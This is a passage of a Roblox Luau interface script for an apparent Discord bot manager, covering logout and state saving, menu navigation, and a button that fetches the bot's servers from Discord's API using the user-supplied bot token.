	updateFetchServerLabel()
	chatPolling = false
	chatToken = chatToken + 1
	savedState.autoLoggedIn = false
	saveState()
	refreshSavedBotsList()

	circleCollapseClose(MainFrame, function()
		TokenBox.Text = ""
		StatusLabel.Text = ""
		circleExpandOpen(LoginFrame, UDim2.new(0, 560, 0, 340), UDim2.new(0.5, 0, 0.5, 0))
	end)
end)

MenuBtn.MouseButton1Click:Connect(function()
	if BotMainPage.Visible then
		CenterCard.Visible = not CenterCard.Visible
	else
		showBotMainPage()
	end
end)

SelectServerBtn.MouseButton1Click:Connect(function()
	hideAllTopPages()
	ServerSelectPage.Visible = true
	recordLastMenu("تحديد السيرفر")
	if activeToken then
		task.spawn(function()
			local headers = { ["Authorization"] = "Bot " .. activeToken }
			local _, guildsData = httpJson("GET", "https://discord.com/api/v10/users/@me/guilds", headers, nil)
			if type(guildsData) == "table" then
				currentGuilds = guildsData
				refreshServerList()
			end
		end)
	end
end)

PunishedMenuBtn.MouseButton1Click:Connect(function()
	showPunishedPage()
end)

FetchMenuBtn.MouseButton1Click:Connect(function()
	showFetchServerPage()
end)

refreshSavedBotsList()
refreshPunishedList()
circleExpandOpen(LoginFrame, UDim2.new(0, 560, 0, 340), UDim2.new(0.5, 0, 0.5, 0))

